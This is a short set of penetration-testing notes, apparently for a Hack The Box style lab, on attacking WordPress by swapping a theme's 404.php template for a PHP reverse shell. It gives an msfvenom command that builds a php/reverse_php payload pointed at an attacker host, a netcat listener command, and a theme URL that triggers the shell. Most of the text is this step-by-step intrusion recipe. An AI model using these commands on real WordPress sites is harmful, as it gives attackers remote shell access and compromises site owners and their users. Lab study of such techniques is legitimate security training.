## Goals
* Special attacks on WordPress

## Scan
* https://github.com/lethanhtung01011980/Notes/wiki/Web-Enumeration#wordpress-scan

## Reverse Shell
* To change 404 Template (404.php) into php-reverse-shell.php
![image](https://user-images.githubusercontent.com/55306768/85097889-2a35f480-b223-11ea-957d-c40b821b9c95.png)

PHP Reverse shell:
* https://github.com/lethanhtung01011980/Notes/wiki/Create-reverse-shell-payload#web-full-shell
* PHP special reverse shell: https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php
* PHP: msfvenom -p php/reverse_php LHOST=Attacker_IP LPORT=Attacker_Listener_Port -f raw > shell.php

Trigger reverse shell
* nc -nlvp 5678
* Depend on theme: http://apocalyst.htb/wp-content/themes/twentyseventeen/404.php
